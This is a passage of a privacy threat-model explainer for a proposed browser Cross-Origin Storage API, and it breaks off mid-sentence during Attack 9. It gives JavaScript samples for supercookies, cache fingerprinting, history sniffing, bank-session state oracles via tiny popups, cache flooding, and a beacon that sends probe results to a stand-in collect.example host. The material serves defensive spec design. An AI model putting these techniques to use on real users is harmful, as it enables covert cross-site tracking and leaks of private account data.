# Privacy and Cross-Origin Storage

[Cross-Origin Storage](README.md) (COS) is a content-addressable cache shared
across origins. COS identifies a file by the cryptographic hash of its contents,
with no reference to where those contents came from. The hash doubles as an
integrity guarantee: the browser verifies the bytes against it at write time, so
a site can use an entry some other origin stored without having to trust that
origin. A site requests a file by hash, and the browser serves it without a
network request when _(i)_ it already has bytes matching that hash, and _(ii)_
the entry's sharing scope permits the requesting origin to see them.

The benefit is the elimination of redundant downloads. A file fetched on one
site is available immediately on the next, reducing bandwidth, load latency,
disk usage, and energy consumption. Typical candidates are AI models,
WebAssembly modules, JavaScript libraries, game engines, and web fonts.

The COS cache is unpartitioned by design, which is where both the benefit and
the exposure come from. Whether a given hash is present depends on which other
sites the user visited and what those sites stored, so every answer crosses a
site boundary.

**Mitigations need to carefully balance between ensuring the user's privacy and
maintaining the usefulness of the feature.** Restrictions severe enough to
eliminate every attack described here would also eliminate the sharing that
motivates the feature.

## Glossary

### Sharing scope

The `origins` value a write declares, which decides who can later learn that the
entry exists. A storing origin can always read back what it wrote under the
top-level site it wrote under, mirroring the partitioned Cache API, and that
access needs no declaration. Scopes add up and are never removed, so an entry's
sharing only ever widens. See [COS entry](README.md#cos-entry) and
[Availability gating](README.md#availability-gating). A write declares one of
three scopes.

- **Same-site scope.** The default, which a write selects by passing no
  `origins` value. Same-site origins of a storing origin can read the entry
  under that same top-level site.

  ```js
  await navigator.crossOriginStorage.requestFileHandle(hash, { create: true });
  ```

- **List scope.** Only the named origins can read the entry, whether or not the
  hash is on the PHL. The list is capped in length and bounded by the
  byte-supplying origin's
  [`Cross-Origin-Storage-Allow-Origin`](README.md#the-cross-origin-storage-allow-origin-header)
  header.

  ```js
  await navigator.crossOriginStorage.requestFileHandle(hash, {
    create: true,
    origins: ['https://calculate.example', 'https://write.example'],
  });
  ```

- **Global scope.** Any origin can read the entry, provided the hash is on the
  PHL. GREASE'ing may still withhold it.

  ```js
  await navigator.crossOriginStorage.requestFileHandle(hash, {
    create: true,
    origins: '*',
  });
  ```

### Public Hash List (PHL)

A shared, vendor-neutral allowlist of hashes. A hash is admitted after evidence
that its resource is deployed widely enough that confirming its presence says
nothing about an individual. That evidence is reviewed once, at admission, so at
query time the browser only tests list membership. The list gates the global
scope (`origins: '*'`) and nothing else. See the
[PHL explainer](public-hash-list/phl-explainer.md).

### GREASE'ing

The browser occasionally reporting a file as absent although it holds it, so a
site cannot read a negative answer as proof of absence. It applies only to reads
that qualify through the global scope, and browsers withhold it for files whose
size would make a spurious re-download disproportionate.

### Lookup budget

A cap the explainer proposes on how many cross-site lookups a site may perform
in a time window, on the order of 8 to 16. Lookups for files the requesting site
stored itself stay free. The budget belongs to the top-level site, so every
frame on the page draws from the same one. A top-level page the user neither
opened from the browser's own UI nor reached through a click draws on the budget
of the page that navigated it there. The budget persists across reloads and
tabs, and counts every surface that reaches the cache.

### Prevalence

The share of devices holding a given file, which sets what one answer about it
is worth. A file half of devices hold yields the most entropy per query, a
near-universal file yields almost none, and a positive answer on a rare file is
worth the most of all.

## Background

Any party holding a file's bytes can compute its hash and query it, so the
addressable set spans the public web and anything the attacker authors.

Almost every attack below runs on the global scope, the one under which an
origin with no prior relationship to an entry learns that it exists. A tracker
cannot approximate the web with an explicit list, and the same-site default
carries nothing across a site boundary, since the spec keys it to the top-level
site of the write, even for a frame embedded on several sites
([Attack 1, Variant 1](#variant-1-a11-through-an-embedded-frame)).

Each COS lookup (or probe) returns one bit. Roughly **32 bits index a population
of several billion**, since 2³² is about 4.3 billion. That is the scale every
attack below accumulates toward and every mitigation tries to bound. How much an
attacker reaches in practice is an empirical question:
[Gómez-Boix et al.](https://doi.org/10.1145/3178876.3186097) (WWW 2018) analyzed
2,067,942 browser fingerprints from a top-15 French website and found 33.6% of
them unique, against the rates above 80% that earlier, self-selected samples had
reported. [Pugliese et al.](https://doi.org/10.2478/popets-2020-0041)
(PoPETs 2020) followed 1,304 users for three years with ground truth at the user
level and found 67.6% to 93.1% of them trackable, depending on the device split
and feature set, with trackable fingerprints staying stable for a mean of 3.1 to
3.4 weeks.

## Attacks

### Overview

The following sections present fourteen attacks, each with its objective and how
far a mitigation reaches against it. **Partially** means the mitigations raise
the cost and slow accumulation without ending the attack. **Completely** means
they close the evasion the attack targets. **No** means no mitigation below
reaches the attack at all. **By design** means the current design already rules
the attack out, and it appears here because relaxing that property would reopen
it.

#### Attacks a user agent has to bound by rule

| Attack                                                                                                          | Objective                                                                                                  | Solvable with mitigation                                                                                                         |
| --------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------- |
| [A1: Supercookie](#attack-1-a1-supercookie)                                                                     | Recognize the same device across unrelated sites, through an identifier the tracker plants and reads back. | **Partially**. The spec keys sharing scopes to the top-level site, which closes A1.1. Cap the writes and the cross-site lookups. |
| [A2: Cache-based fingerprinting](#attack-2-a2-cache-based-fingerprinting)                                       | Recognize the same device across unrelated sites, through the files it already happens to hold.            | **Partially**. Cap the cross-site lookups.                                                                                       |
| [A3: Attribute inference](#attack-3-a3-attribute-inference)                                                     | Assign the user to a targeting cohort, with no identifier involved at any point.                           | **Partially**. Cap the cross-site lookups, and keep revealing files off the PHL.                                                 |
| [A4: History sniffing](#attack-4-a4-history-sniffing)                                                           | Establish that a device visited one particular site, with no cooperation from that site.                   | **Partially**. Cap the cross-site lookups, and narrow the sharing scopes sites declare.                                          |
| [A5: Targeted de-anonymization](#attack-5-a5-targeted-de-anonymization)                                         | Decide whether an anonymous visitor is one specific person the attacker already knows.                     | **No**. Only a user prompt, or lying about large files, would mitigate the attack.                                               |
| [A6: Induced write as a state oracle](#attack-6-a6-induced-write-as-a-state-oracle)                             | Learn the state of a user's account on another site, by making that site write and asking whether it did.  | **Partially**. Apply the declared sharing scope only after a user gesture.                                                       |
| [A7: Query oracle through result-dependent caching](#attack-7-a7-query-oracle-through-result-dependent-caching) | Read private data out of another site, by choosing what that site is asked.                                | **Partially**. Apply the declared sharing scope only after a gesture, and cap the cross-site lookups.                            |
| [A8: Cache flooding](#attack-8-a8-cache-flooding-to-force-eviction)                                             | Control what the device holds, by filling the cache until the browser reclaims space.                      | **Partially**. Cap the writes by size.                                                                                           |
| [A9: Sybil attack on the budget](#attack-9-a9-sybil-attack-on-the-budget)                                       | Spend more lookups than the budget allows, by presenting as several origins or sites.                      | **Partially**. Tie the cap to the top-level site, and carry it across navigations the user did not make.                         |
| [A10: Rate-limit evasion by reload](#attack-10-a10-rate-limit-evasion-by-reload)                                | Spend more lookups than the budget allows, by resetting the counter that holds it.                         | **Completely**. Keep the cap across reloads and site-requested clearing.                                                         |
| [A11: Combining integration points](#attack-11-a11-cross-site-leak-by-combining-cos-integration-points)         | Obtain lookups the budget never counts, by taking paths that return nothing to the page.                   | **Completely**. Apply the cap to every surface.                                                                                  |
| [A12: GREASE'ing evasion](#attack-12-a12-greaseing-evasion)                                                     | Recover the answers GREASE'ing withholds, by making the noise cancel, repeat, or never apply.              | **Partially**. Make the lie depend on the origin and a time period.                                                              |

#### Attacks the design already rules out

| Attack                                                                                                         | Objective                                                                       | Solvable with mitigation                                                    |
| -------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------- | --------------------------------------------------------------------------- |
| [A13: Existence oracle through in-progress writes](#attack-13-a13-existence-oracle-through-in-progress-writes) | Learn whether the device holds a file in the cases where a read refuses to say. | **By design**. Make a `create` request reveal nothing about what is stored. |
| [A14: Timing side channel](#attack-14-a14-timing-side-channel)                                                 | Read the answer a refusal withholds, out of how long the refusal takes.         | **By design**. Keep every refusal identical in content and timing.          |

### Shared setup

Every sample below builds on these three declarations: a shorthand for the API
entry point, a `has()` helper that runs one lookup and reports the single bit an
attacker learns from it, and the object shape that names a hash.

```js
const cos = navigator.crossOriginStorage;

// One probe. True when the browser holds the file and will disclose it to
// this origin, false when it refuses for any reason. The attacker cannot tell
// the reasons apart, which is what Attack 14 tries to change.
const has = async (h) => !!(await cos.requestFileHandle(h).catch(() => 0));

// Hashes appear as this pair throughout, with the digest truncated.
const example = { algorithm: 'SHA-256', value: '8f43…' };
```

### Attack 1 (A1): Supercookie

#### Objective

The objective is to recognize the same device across unrelated sites, through an
identifier the tracker plants and later reads back.

#### Description

The tracker picks a set of small files and stores a per-device subset on the
first site, one bit per file. A query for the same set on a second site recovers
the subset. Eviction and the per-origin storage limit bound its lifetime and
size, and the tracker refreshes it on each visit.

The tracker can do this in four ways.

##### Variant 1 (A1.1): Through an embedded frame

Both sites embed an iframe from `tracker.example` and give it
`allow="cross-origin-storage"`, so the tracker writes under its own origin. A
storing origin can always read its own entries, so the recovery bypasses the
Public Hash List, GREASE'ing, and the `origins` lists entirely. Nothing checks
the files, so the tracker mints its own marker resources: a few hundred random
bytes each, keyed by their SHA-256. Those hashes exist nowhere else on the web,
so no organic cache hit can fake a positive.

```html
<!-- On every embedding site. -->
<iframe src="https://tracker.example/" allow="cross-origin-storage"></iframe>
```

```js
// Inside the frame, so every call runs as tracker.example, on every site.

// One minted file per bit of the identifier.
const trackerHashes = [
  { algorithm: 'SHA-256', value: '4d7a…' },
  /* …31 more */
];

// Read first: a storing origin sees whatever it stored on any earlier site.
// One hit or miss per hash, and those 32 answers are the identifier.
let bits = await Promise.all(trackerHashes.map(has));

// Nothing came back, so this is a new device. Mint an identifier and
// store the file for each bit that is set, fetching bytes only for those.
if (!bits.includes(true)) {
  bits = randomBits(trackerHashes.length);
  for (const [i, hash] of trackerHashes.entries()) {
    if (!bits[i]) continue;
    const handle = await cos.requestFileHandle(hash, { create: true });
    const w = await handle.createWritable();
    await w.write(await loadTrackerFile(i));
    await w.close();
  }
}

const id = bits.join(''); // '10110…'
```

This is the cross-site state that storage partitioning took away from embedded
frames. Every major browser keys a third-party frame's cookies, IndexedDB, and
Cache Storage to the top-level site, so the same frame on two sites sees two
unrelated stores. Without the same key in COS, the variant would need nothing
more than a storing origin's access to its own entries. Its reads would bypass
the lookup budget and the gesture gate. The spec keys every sharing scope except
the global one to the top-level site of the write
([Mitigation 10](#mitigation-10-m10-sharing-scopes-keyed-to-the-top-level-site)),
which closes this variant.

The `allow` attribute is a weak gate in practice. An embed with a legitimate use
for COS asks for it in the snippet publishers paste, and a publisher has no way
to see what else the frame stores.

**Example.** `chatter.example` sells an embeddable comment section that
moderates on the device with a 30 MB classifier, cached in COS, and its install
snippet carries `allow="cross-origin-storage"` for that reason. A food blog and
a local newspaper both paste it. On the blog, the frame finds none of its 32
marker hashes, mints an identifier, and stores a few hundred bytes for each bit
that is set. Three days later the same frame on the newspaper reads those 32
hashes back, exactly and free of charge, and attributes both visits to one
device, with third-party cookies switched off throughout.

##### Variant 2 (A1.2): Through the Public Hash List

A tracker running as the site's own script writes under that site's origin,
unreadable elsewhere. Reaching it from a second site requires
[Public Hash List](public-hash-list/phl-explainer.md) hashes written with
`origins: '*'`. The tracker therefore carries the identifier in a subset of
listed files that are small and, despite being on the PHL, comparatively rare.
This variant is noisier: organic cache hits produce false positives, and
GREASE'ing produces false negatives, so the tracker adds redundancy.

```js
// The marker resources have to be on the PHL, so the tracker picks small
// ones that few devices are likely to hold.
const phlHashes = [
  { algorithm: 'SHA-256', value: 'e3b0…' },
  /* …31 or more, for redundancy */
];

// Runs as each site's own script. The read reaches entries another site
// wrote, because the global scope covers unrelated origins.
let bits = await Promise.all(phlHashes.map(has));

// Organic cache hits set a few bits on any device, so the test for an
// unmarked device relies on the redundancy the identifier carries.
if (!looksMarked(bits)) {
  bits = randomBits(phlHashes.length);
  for (const [i, hash] of phlHashes.entries()) {
    if (!bits[i]) continue;
    // `origins: '*'` is what the next site's read needs, and the browser
    // only honors it for hashes on the Public Hash List.
    const opts = { create: true, origins: '*' };
    const handle = await cos.requestFileHandle(hash, opts);
    const w = await handle.createWritable();
    await w.write(await loadPhlFile(i));
    await w.close();
  }
}
```

**Example.** The same two visits as in Variant 1, with the tracker running as
each site's own script and the marker resources drawn from the PHL.

##### Variant 3 (A1.3): Through the list scope

The tracker mints its marker resources as in Variant 1, so the answers stay
noiseless. A minted hash never reaches the PHL, so the global scope is closed to
it, and the list scope carries the read instead: it works for any hash, and
GREASE'ing leaves it alone. The tracker runs first-party on both sites, so no
frame and no `allow="cross-origin-storage"` is involved.

Two things bound it. Site A's write has to name site B ahead of time, and the
declared list is intersected with what site A's own
[`Cross-Origin-Storage-Allow-Origin`](README.md#the-cross-origin-storage-allow-origin-header)
response header authorizes, which injected script cannot forge. The length cap
applies to each entry's list, and minted hashes cost nothing, so the cap limits
how many origins one set of marker resources reaches and leaves the number of
sets open. With a cap of five, a group of 40 sites links every pair by writing
eight sets per site, each naming a different five partners. What bounds the
network is the header, which the operator controls, and the write limit
([Mitigation 8](#mitigation-8-m8-a-write-limit-on-count-and-bytes)), at about
256 writes per site for that group.

```js
// The tracker's own files, so these hashes exist nowhere else on the web.
const mintedHashes = [
  { algorithm: 'SHA-256', value: 'b40d…' },
  /* …31 more */
];

// On site A, as site A's own origin: mint the identifier and name site B as
// the one origin allowed to read it back.
const bits = randomBits(mintedHashes.length);
const opts = { create: true, origins: ['https://siteb.example'] };
for (const [i, hash] of mintedHashes.entries()) {
  if (!bits[i]) continue;
  const handle = await cos.requestFileHandle(hash, opts);
  const w = await handle.createWritable();
  await w.write(await mintTrackerFile(i));
  await w.close();
}
```

```js
// Later on site B, first-party as https://siteb.example, the origin site A
// named. The answers are noiseless, because nobody else holds these bytes.
const recovered = await Promise.all(mintedHashes.map(has));
```

**Example.** `newspaper.example` and `magazine.example` belong to one publisher,
which is what lets the newspaper's response header authorize the magazine's
origin. A reader marked while reading the newspaper is recognized on the
magazine, with no shared cookie and no frame on either site.

**Residual risk.** This variant is accepted as residual risk of the list scope.
It cannot run against a site: the operator has to send the header, so the party
doing the linking is the party accountable for the sites being linked. It also
cannot be removed while the list scope exists, since any file the listed sites
share discloses its presence among them, and minting dozens of small marker
files is what turns that into an identifier, which the write limit prices.

The capability it hands that operator is real. A frame from one property
embedded on another and asked over `postMessage()` sees partitioned storage, so
it holds nothing the first property stored. Link decoration carries an
identifier only when the reader clicks from one property to the other, and
browsers strip and bounce-limit it. A shared sign-in works only once the reader
signs in on both. This variant links a reader who reaches each site
independently, without any of that.
[Related Website Sets](https://privacysandbox.google.com/blog/update-on-plans-for-privacy-sandbox-technologies)
were the sanctioned mechanism for linking domains a company owns, and Chrome
retired them in October 2025.

##### Variant 4 (A1.4): Through the tracker's own first-party list

Variant 3 with the tracker as the operator. A redirect through
`tracker.example`, which a user never notices, makes it the top-level page for a
moment. It mints its marker resources there and writes them with an `origins`
list naming the sites where its script runs first-party, and its own
`Cross-Origin-Storage-Allow-Origin` header authorizes them. A list written
first-party admits its origins wherever they run first-party, so the tracker's
script on each named site reads the markers back, exactly and without the PHL.
The header is no safeguard here, because the party it asks is the tracker.

Each write's list is capped at a handful of origins, and the tracker needs a
top-level visit to rewrite the markers, which browsers' bounce-tracking
mitigations target. The write limit
([Mitigation 8](#mitigation-8-m8-a-write-limit-on-count-and-bytes)) prices the
marker resources as in the other variants. The reads count against the lookup
budget ([Mitigation 1](#mitigation-1-m1-cross-site-lookup-budget)). The spec
charges every lookup answered by a first-party `origins` list written under
another top-level site (see
[Availability gating](https://wicg.github.io/cross-origin-storage/#availability-gating)),
so reading 32 markers back takes 32 lookups, paced like any other cross-site
lookup.

**Example.** A news site redirects a click on an ad through `tracker.example`
and back. During that moment, `tracker.example` writes 32 marker files listing
the news site, a shopping site, and three more that embed its script. Over the
following weeks, its script on the shopping site reads the 32 markers back as
the shopping site's own origin, a budget's worth at a time, and links the two
visits.

### Attack 2 (A2): Cache-based fingerprinting

#### Objective

The objective is to recognize the same device across unrelated sites, through
the files it already happens to hold.

#### Description

The distinguishing signal is whatever the device accumulated through ordinary
browsing. The tracker writes nothing.

Entropy per query peaks at a prevalence near one half, so near-universal files
contribute nothing and the informative ones are those roughly half of devices
hold. Enough of them yield a pattern unique to a device, supporting cross-site
linking. Correlated files reduce the yield, since a font family's subsets and a
model's shards arrive together and are effectively one observation.

```js
// Nothing is written, so the probe set is chosen purely for yield: PHL hashes
// the tracker measured near one half prevalence on its own panel, and one file
// per correlated family, so a font's subsets do not count as several
// observations.
const probes = [
  { algorithm: 'SHA-256', value: 'c1f5…' },
  /* …59 more */
];

// The pattern of hits is the fingerprint. The same script on another site
// computes it again and compares.
const fingerprint = (await Promise.all(probes.map(has))).join('');
```

Reliability is lower than Attack 1, because the tracker works with whatever the
device holds. It needs no cooperation from the embedding sites beyond script
inclusion, and it leaves nothing a user could find or clear.

#### Example

The same analytics script on a recipe blog and a local newspaper queries the
same 60 libraries and fonts. The patterns match across both visits, so the
script attributes them to one device and merges the browsing records.

### Attack 3 (A3): Attribute inference

#### Objective

The objective is to assign the user to a targeting cohort, with no identifier
involved at any point.

#### Description

Files carry semantics: a Japanese font subset implies a reading language, a game
engine implies browser gaming, a speech model implies dictation, and an office
suite's proofreading model implies use of that suite. Presence alone assigns the
cohort.

```js
// Each probe is picked for what holding the file implies about the user, and
// carries the attribute it evidences.
const semantics = [
  { value: 'd31b…', attribute: 'runs local inference' },
  { value: '6ea0…', attribute: 'reads Japanese' },
  /* …6 more */
];

// The positives are the cohort. Nothing is written, and nothing here
// separates this device from any other holding the same files.
const cohort = [];
for (const { value, attribute } of semantics) {
  if (await has({ algorithm: 'SHA-256', value })) cohort.push(attribute);
}
```

Sensitivity varies with the file. A model distributed by a mental health or
addiction support application supports a strong inference about the user, and
the browser has no basis for distinguishing that query from a query for a font.
Keeping such a model off the global scope is the PHL's job.

#### Example

An advertising script queries seven in-browser AI models and finds one,
establishing that the device runs local inference. An eighth query, for the
Japanese subset of a common font, is also positive, establishing a language
attribute.

### Attack 4 (A4): History sniffing

#### Objective

The objective is to establish that a device visited one particular site, with no
cooperation from that site.

#### Description

The attacker starts on the target site, `game67.example`. One visit shows which
COS-eligible resources it fetches, and those are the candidate hashes. Mapping
where else each of those is deployed yields the roster that later answers are
read against.

`game67.example` is built with a popular game engine, and the attacker has
observed about 200 games shipping the same engine build. A probe on that hash
comes back positive, which places the device on one of those 200 but does not
tell the attacker yet which. That same answer already supports the weaker claim
of Attack 3, that this is someone who plays browser games. Naming the site takes
more probes.

Composing probes narrows it, and every file probed is widely deployed in its own
right, so each one passes PHL admission. `game67.example` also embeds a cookie
banner library served identically to some 2,000 pages, three of them among the
200 games. A positive on that hash leaves `game12.example`, `game67.example`,
and `game88.example`. A third probe, on an ad SDK bundle present on thousands of
pages and used by `game67.example`, leaves one. Each positive is also consistent
with an unrelated visit elsewhere, so the result is evidence short of proof,
sharpening the fewer sites a person visits. Per-resource k-anonymity carries no
guarantee over conjunctions.

Building that roster is the expensive half, since an answer about contents says
nothing about a site until a deployment map names the sites. Trackers assemble
one from what their own script sees load across the sites carrying it, and from
public crawls like the [HTTP Archive](https://httparchive.org/) and
[Common Crawl](https://commoncrawl.org/), neither of them complete, so a map
understates where a file appears.

```js
// Each probe is a file whose deployment the attacker mapped beforehand, so a
// hit says the device visited at least one origin in that set. Every one of
// these files is widely deployed, so each passes PHL admission, and each set
// below runs to hundreds or thousands of entries, truncated to two here.

// The engine build, which about 200 games ship.
const engineGames = [
  'https://game1.example',
  /* …and many more games */
  'https://game67.example', // ← the target
  'https://game88.example',
  /* …and many more games */
];

// The cookie banner library, on some 2,000 pages, three of them games.
const cookieBanner = [
  'https://blog.example',
  'https://game12.example',
  /* …and many more pages */
  'https://game67.example', // ← the target
  'https://forum.example',
  /* …and many more pages */
];

// The ad SDK bundle, on thousands of pages, one of them a game.
const adSdk = [
  'https://shop.example',
  'https://news.example',
  /* …and many more pages */
  'https://game67.example', // ← the target
  'https://video.example',
  /* …and many more pages */
];

const deployments = new Map([
  ['a7c2…', engineGames],
  ['9f04…', cookieBanner],
  ['5b31…', adSdk],
]);

const hits = [];
for (const [value, sites] of deployments) {
  if (await has({ algorithm: 'SHA-256', value })) hits.push(sites);
}

// The overlap is the shortest history consistent with every hit, here just
// `game67.example`. It is a hypothesis: visits to a different site in each
// set produce the same answers, so the tracker weighs that against how much
// it expects this device to browse.
const overlap = hits.length
  ? hits.reduce((a, b) => a.filter((site) => b.includes(site)))
  : [];
```

#### Example

An ad network's script on an unrelated news site runs the three probes and gets
three positives. It records the reader as having been on `game67.example`, a
site that never loaded that script and never consented to the disclosure.

### Attack 5 (A5): Targeted de-anonymization

#### Objective

The objective is to decide whether an anonymous visitor is one specific person
the attacker already knows.

#### Description

What matters here is how much a single positive answer tells the attacker. A hit
on a file that one device in ten thousand holds carries about 13 bits, and a hit
on a file most devices hold carries almost none. Where an attacker has reason to
think a specific person holds an unusual file, one query on a page that person
loads approximates a test for that person.

Large AI models suit this well. Few devices hold any given one, they persist
across long intervals, and the size-proportionate rule withholds GREASE'ing from
files whose spurious re-download would be disproportionate, so the answer is
noise-free exactly where it is most identifying.

```js
// One hash: a model held by a few thousand devices worldwide, so its
// prevalence is around 10⁻⁴, and the attacker has reason to think this
// particular person holds it.
const target = { algorithm: 'SHA-256', value: '0b8e…' };

// On a page the suspected account is reading, a positive is some 13 bits of
// evidence. The file is large enough that the size-proportionate rule
// withholds GREASE'ing, so the answer carries no noise.
if (await has(target)) linkToAccount(suspectedAccount);
```

#### Example

A researcher's work involves an uncommon medical imaging model that a few
thousand devices worldwide hold, so their browser has it stored. The attacker
runs a forum where that researcher is suspected of posting anonymously, and adds
one probe for the model's hash to the pages the account is reading. It comes
back positive, which is substantial grounds for tying the account to the
researcher.

### Attack 6 (A6): Induced write as a state oracle

#### Objective

The objective is to learn the state of a user's account on another site, by
making that site write and then asking whether it did.

#### Description

What a site stores depends on where the user is inside it. A signed-in dashboard
loads a charting library that the marketing pages never touch, and a media
player bundle appears once a subscription is active. A site that stores those
files in COS has made its own per-user state observable to whoever can read the
entry.

Two conditions narrow this sharply. The entry has to qualify under the global
scope, so the hash has to be on the PHL, which the site's logo or any other file
unique to it never reaches. What passes that filter is the widely deployed
resource that one state alone pulls in: the charting library, a common player
bundle, a font subset. Thousands of devices hold those files for unrelated
reasons, so a single positive answer is ambiguous.

The attacker removes that ambiguity by probing first. A negative answer
establishes that the device does not hold the file, and that is the only
starting point the attack works from. A positive answer means this device can
tell the attacker nothing, so it moves on to the next one. From a negative
start, it makes the victim site run inside the user's own session, which a popup
or a framed navigation does, carrying the user's cookies. `SameSite=Lax` sends
them on the top-level navigation a popup performs, so the session is live for
that load. A second probe then settles it, because a file that was absent before
that load and present after it can only have arrived from it.

```js
// A charting library that bank.example loads on its signed-in dashboard and
// nowhere else, deployed widely enough to be on the PHL, so any origin may ask.
const dashboardOnly = { algorithm: 'SHA-256', value: '3c9d…' };

// Establish the baseline. A positive here says nothing, because thousands of
// unrelated sites ship this same file.
if (await has(dashboardOnly)) return;

// Run the victim site as the user. The dashboard renders, and stores, only if
// the session is live.
const popup = open('https://bank.example/', '_blank', 'width=1,height=1');
setTimeout(() => popup.close(), 3000);

// The second answer belongs to that load, and the bank disclosed nothing.
const signedIn = await has(dashboardOnly);
```

Two lookups and one induced load, so a lookup budget of 8 never binds and the
whole sequence fits in a single page view.

#### Example

`evil.example` establishes that the dashboard library is absent, opens
`bank.example` in a 1×1 popup, closes it three seconds later, and probes again.
The second answer is positive, so this reader holds a live session at that bank,
which is what a phishing campaign needs to choose its possible attack targets.
The bank served no byte to `evil.example` and has no way to observe that any of
this happened.

### Attack 7 (A7): Query oracle through result-dependent caching

#### Objective

The objective is to read private data out of another site, by choosing what that
site is asked and observing what it stores.

#### Description

Attack 6 reads one bit about a session. The same machinery reads the data inside
an account wherever a site's storage depends on a query the attacker supplies. A
search endpoint is the clearest case. Its empty-results page loads a sad face
image, and a populated one loads a table widget. Each page stores what it loads.
The query travels in the URL, so the attacker picks it.

Each induced load then answers one question about data the attacker cannot see.
"Does this account have a transaction matching `acme`" costs one load and one
probe, and the answers compose the way search results do, so an attacker walks a
list of merchants, correspondents, or amounts.

```js
// bank.example renders its empty-results page with a sad face image that a
// populated result page never loads. Both files are common enough for the PHL.
const emptyStatePicture = { algorithm: 'SHA-256', value: 'ae51…' };

// One question per iteration, each answered by what the victim site stores.
const merchants = ['pharmacy', 'casino', 'lawyer'];
const found = [];
for (const q of merchants) {
  await flushCache(emptyStatePicture); // Attack 8, to reset the baseline
  const url = `https://bank.example/transactions?q=${q}`;
  const popup = open(url, '_blank', 'width=1,height=1');
  await settle(popup);
  // No empty-state file means the query matched something.
  if (!(await has(emptyStatePicture))) found.push(q);
}
```

This costs more than Attack 6 and yields more. Every question needs its own
load, its own reset, and its own lookup, so the lookup budget binds here in a
way it never does on a single-bit probe, and the resets make the attack slow and
heavy on the network. The target is also specific: the attacker has to find a
site whose per-account search is reachable by `GET` and whose storage varies
with the result, and study it beforehand. What it buys is the contents of an
account the attacker cannot sign in to.

#### Example

An attacker walks 40 merchant names through `bank.example`'s transaction search,
one induced load each. Eleven come back as matches, which is a partial statement
for an account the attacker has no credentials for. Every query ran with the
user's own cookies, on a `GET` the bank considers ordinary.

### Attack 8 (A8): Cache flooding to force eviction

#### Objective

The objective is to control what the device holds, by filling the cache until
the browser reclaims space.

#### Description

Every other attack reads a cache the attacker did not arrange, which is what
makes a positive answer ambiguous: the file may have arrived at any time, from
any of the sites that ship it. An attacker who can empty the cache turns it into
a slate it controls, and that is the baseline Attacks 6 and 7 are built on.

The mechanism is ordinary use at volume. Under storage pressure the explainer
expects user agents to reclaim space, for example, by deleting the least
recently used files (see [Eviction](README.md#eviction)). The attacker's own
entries are the most recently used, so what leaves is what other sites stored.

```js
// Write until the browser refuses, then continue from the next origin.
for (const filler of fillerFiles) {
  try {
    const handle = await cos.requestFileHandle(filler.hash, { create: true });
    const w = await handle.createWritable();
    await w.write(await fetch(filler.url).then((r) => r.blob()));
    await w.close();
  } catch {
    break; // QuotaExceededError: this origin has spent its storage limit.
  }
}
```

The per-origin storage limit (see
[Storage and write limits](README.md#storage-and-write-limits)) is what bounds
one origin. It is keyed to the origin, and an attacker brings as many origins as
it cares to, which is Attack 9's move applied to the write path.

```html
<!-- Sixteen subdomains, sixteen storage limits, one flood. -->
<iframe src="https://f0.tracker.example/" allow="cross-origin-storage"></iframe>
<iframe src="https://f1.tracker.example/" allow="cross-origin-storage"></iframe>
<!-- …f2 through f15 -->
```

What bounds it in practice is the transfer. Filling a cache sized for AI models
means moving gigabytes, which takes time, appears in the network panel, and
costs the user on a metered connection. Eviction is also indiscriminate: the
attacker names no entry and drops everything colder than its own flood, so
resetting one answer takes the user's whole cache with it.

#### Example

A tracker's page embeds sixteen frames on sixteen subdomains, each writing
filler until it gets a `QuotaExceededError`. Some gigabytes later the entries
the device had accumulated are gone, and the tracker runs Attack 6 against a
baseline it arranged itself. The user pays twice, once for the flood and again
in re-downloads across the sites they visit next.

### Attack 9 (A9): Sybil attack on the budget

#### Objective

The objective is to spend more lookups than the budget allows, by presenting as
several origins or several sites.

#### Description

A [Sybil attack](https://doi.org/10.1007/3-540-45748-8_24) is one party posing
as many, which defeats any quota that assumes one allowance per participant.
Here the attacker multiplies the budget by the number of identities it brings,
in two ways: [origins on one page](#variant-1-a91-several-origins-on-one-page)
and
[sites along a navigation chain](#variant-2-a92-several-sites-along-a-navigation-chain).

##### Variant 1 (A9.1): Several origins on one page

A budget keyed to the requesting origin multiplies by the number of origins the
attacker brings. Wildcard DNS makes subdomains free, so one tracker presents as
several origins, embeds each as a frame, partitions the work, and collects the
answers in the parent through `postMessage`. Independent trackers on one page
can pool allowances the same way, making this collusion as well as Sybil.
Sandboxed frames without `allow-same-origin` would be cheaper still, since each
gets a fresh opaque origin without registering anything, and the top-level-site
key pools them into the same allowance as well.

The orchestrator page embeds one frame per origin.

```html
<!-- Four attacker-controlled subdomains, so four separate allowances. -->
<iframe src="https://a0.tracker.example/" allow="cross-origin-storage"></iframe>
<iframe src="https://a1.tracker.example/" allow="cross-origin-storage"></iframe>
<!-- …a2 and a3 -->
```

Each frame spends its own origin's whole allowance on a disjoint slice.

```js
// `n` is this frame's index, 0 through 3, over the same `probes` as Attack 2.
const mine = probes.slice(n * 8, n * 8 + 8);
parent.postMessage(await Promise.all(mine.map(has)), '*');
```

The orchestrator reassembles 32 answers out of four allowances of eight.

```js
const answers = [];
addEventListener('message', (e) => answers.push(...e.data));
```

**Example.** At eight lookups per origin per window, four frames on four
attacker-controlled subdomains spend eight each on disjoint sets, yielding 32
answers in one page view. This is why the explainer keys the budget to the
top-level site, shared across every frame.

##### Variant 2 (A9.2): Several sites along a navigation chain

Keying the budget to the top-level site moves the Sybil from origins to sites. A
registrable domain costs a few dollars a year, and each one brings its own
allowance the moment it becomes the top-level page. A chain of navigations makes
each colluding site top-level in turn: `a.example` spends its allowance, then
sends the tab to `b.example`, which spends its own, and so on until the
identifier is complete. A token in the URL joins the slices into one record on
the collecting server, and the marked or naturally cached files supply the part
that stays stable from one visit to the next.

Every hop has to be a page that loads, since a server-side redirect never
creates a document that could look anything up. So each hop navigates the tab
itself, through script or a `<meta http-equiv="refresh">`, without waiting for
the user. Reading needs no user gesture, so nothing on the way stops a hop from
spending its allowance on arrival.

```js
// On every hop. `n` is this site's place in the chain, 0 for a.example
// through 3 for d.example, over the same `probes` as Attack 2.
const t = new URLSearchParams(location.search).get('t') ?? crypto.randomUUID();
const mine = probes.slice(n * 8, n * 8 + 8);
navigator.sendBeacon(
  `https://collect.example/?t=${t}&n=${n}`,
  JSON.stringify(await Promise.all(mine.map(has))),
);

// Hand the tab to the next site, which arrives with an allowance of its own.
const next = ['b', 'c', 'd'][n];
if (next) location.replace(`https://${next}.example/?t=${t}`);
```

**Example.** A reader clicks a link on a news aggregator that points at
